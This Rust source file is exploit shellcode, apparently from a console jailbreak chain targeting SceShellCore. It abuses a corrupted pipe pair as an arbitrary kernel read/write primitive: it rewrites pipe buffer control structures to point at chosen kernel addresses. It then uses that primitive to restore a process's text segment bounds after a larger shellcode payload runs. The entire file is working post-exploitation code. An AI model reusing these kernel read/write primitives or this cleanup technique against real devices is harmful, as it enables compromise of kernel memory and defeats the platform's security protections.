//! Post-return segment repair shellcode.
//!
//! Rust port of post_return_repair.c. Restores SceShellCore's text segment
//! bounds after the mega shellcode finishes. Uses the crossed pipe pair's
//! fast kernel read/write primitive — no sysctl OIDs needed.

use core::ptr;

type ReadFn = unsafe extern "C" fn(i32, *mut u8, u64) -> i64;
type WriteFn = unsafe extern "C" fn(i32, *const u8, u64) -> i64;

#[repr(C)]
struct PipeBuf {
    cnt: u32,
    in_: u32,
    out: u32,
    size: u32,
    buffer: u64,
}

const _: () = assert!(core::mem::size_of::<PipeBuf>() == 24);

unsafe fn flush_pipe(
    readfn: ReadFn,
    writefn: WriteFn,
    master_rd: i32,
    master_wr: i32,
    control: *mut PipeBuf,
) -> i32 {
    if writefn(master_wr, control as *const u8, 24) != 24 {
        return -1;
    }
    if readfn(master_rd, control as *mut u8, 24) != 24 {
        return -1;
    }
    0
}

unsafe fn kernel_write64(
    readfn: ReadFn,
    writefn: WriteFn,
    master_rd: i32,
    master_wr: i32,
    victim_wr: i32,
    address: u64,
    value: u64,
) -> i32 {
    let mut control = PipeBuf {
        cnt: 8,
        in_: 0,
        out: 0,
        size: 0x4000,
        buffer: address,
    };
    if flush_pipe(readfn, writefn, master_rd, master_wr, &mut control) != 0 {
        return -1;
    }
    let mut val = value;
    if writefn(victim_wr, &mut val as *mut u64 as *const u8, 8) == 8 {
        0
    } else {
        -1
    }
}

unsafe fn kernel_read64(
    readfn: ReadFn,
    writefn: WriteFn,
    master_rd: i32,
    master_wr: i32,
    victim_rd: i32,
    address: u64,
    value: *mut u64,
) -> i32 {
    let mut control = PipeBuf {
        cnt: 8,
        in_: 0,
        out: 0,
        size: 0x4000,
        buffer: address,
    };
    if flush_pipe(readfn, writefn, master_rd, master_wr, &mut control) != 0 {
        return -1;
    }
    if readfn(victim_rd, value as *mut u8, 8) == 8 {
        0
    } else {
        -1
    }
}

/// Post-return segment repair entry point.
///
/// # Safety
///
/// `arg` must point to a valid repair args struct with the layout documented
/// in post_return_repair.c. Function pointers and fds must be valid.
#[no_mangle]
pub unsafe extern "C" fn post_return_repair(arg: *mut u8) -> i32 {
    let a = arg;

    let readfn: ReadFn = ptr::read_unaligned(a.add(0x00) as *const ReadFn);
    let writefn: WriteFn = ptr::read_unaligned(a.add(0x08) as *const WriteFn);
    let master_rd: i32 = ptr::read_unaligned(a.add(0x10) as *const i32);
    let master_wr: i32 = ptr::read_unaligned(a.add(0x14) as *const i32);
    let victim_rd: i32 = ptr::read_unaligned(a.add(0x18) as *const i32);
    let victim_wr: i32 = ptr::read_unaligned(a.add(0x1C) as *const i32);
    let segment_addr_field: u64 = ptr::read_unaligned(a.add(0x20) as *const u64);
    let original_addr: u64 = ptr::read_unaligned(a.add(0x28) as *const u64);
    let segment_size_field: u64 = ptr::read_unaligned(a.add(0x30) as *const u64);
    let original_size: u64 = ptr::read_unaligned(a.add(0x38) as *const u64);
    let status = a.add(0x40) as *mut i32;
    let step = a.add(0x44) as *mut u32;
    let after_addr = a.add(0x48) as *mut u64;
    let after_size = a.add(0x50) as *mut u64;

    *status = -1;
    *step = 0;
    *after_addr = 0;
    *after_size = 0;

    // Input validation
    let readfn_addr = readfn as usize;
    let writefn_addr = writefn as usize;
    if readfn_addr == 0
        || writefn_addr == 0
        || master_rd < 3
        || master_wr < 3
        || victim_rd < 3
        || victim_wr < 3
        || master_rd == master_wr
        || master_rd == victim_rd
        || master_rd == victim_wr
        || master_wr == victim_rd
        || master_wr == victim_wr
        || victim_rd == victim_wr
        || (segment_addr_field >> 48) != 0xffff
        || segment_addr_field <= 0xffff800000000000u64
        || segment_addr_field >= u64::MAX - 8
        || segment_size_field != segment_addr_field + 8
        || !(0x10000..0x800000000000u64).contains(&original_addr)
        || original_size < 6
        || original_size >= 0x800000000000u64 - original_addr
    {
        return -1;
    }

    let mut current_addr: u64 = 0;
    let mut current_size: u64 = 0;
    *step = 1;
    if kernel_read64(
        readfn,
        writefn,
        master_rd,
        master_wr,
        victim_rd,
        segment_addr_field,
        &mut current_addr,
    ) != 0
        || kernel_read64(
            readfn,
            writefn,
            master_rd,
            master_wr,
            victim_rd,
            segment_size_field,
            &mut current_size,
        ) != 0
    {
        *status = -2;
        return -2;
    }
    if current_addr == original_addr && current_size == original_size {
        *after_addr = current_addr;
        *after_size = current_size;
        *step = 6;
        *status = 0;
        return 0;
    }
    if current_addr != 0 || current_size != u64::MAX {
        *status = -3;
        return -3;
    }

    *step = 2;
    if kernel_write64(
        readfn,
        writefn,
        master_rd,
        master_wr,
        victim_wr,
        segment_size_field,
        original_size,
    ) != 0
    {
        *status = -4;
        return -4;
    }
    *step = 3;
    if kernel_read64(
        readfn,
        writefn,
        master_rd,
        master_wr,
        victim_rd,
        segment_size_field,
        after_size,
    ) != 0
        || *after_size != original_size
    {
        *status = -5;
        return -5;
    }
    *step = 4;
    if kernel_write64(
        readfn,
        writefn,
        master_rd,
        master_wr,
        victim_wr,
        segment_addr_field,
        original_addr,
    ) != 0
    {
        *status = -6;
        return -6;
    }
    *step = 5;
    if kernel_read64(
        readfn,
        writefn,
        master_rd,
        master_wr,
        victim_rd,
        segment_addr_field,
        after_addr,
    ) != 0
        || *after_addr != original_addr
    {
        *status = -7;
        return -7;
    }
    *step = 6;
    *status = 0;
    0
}
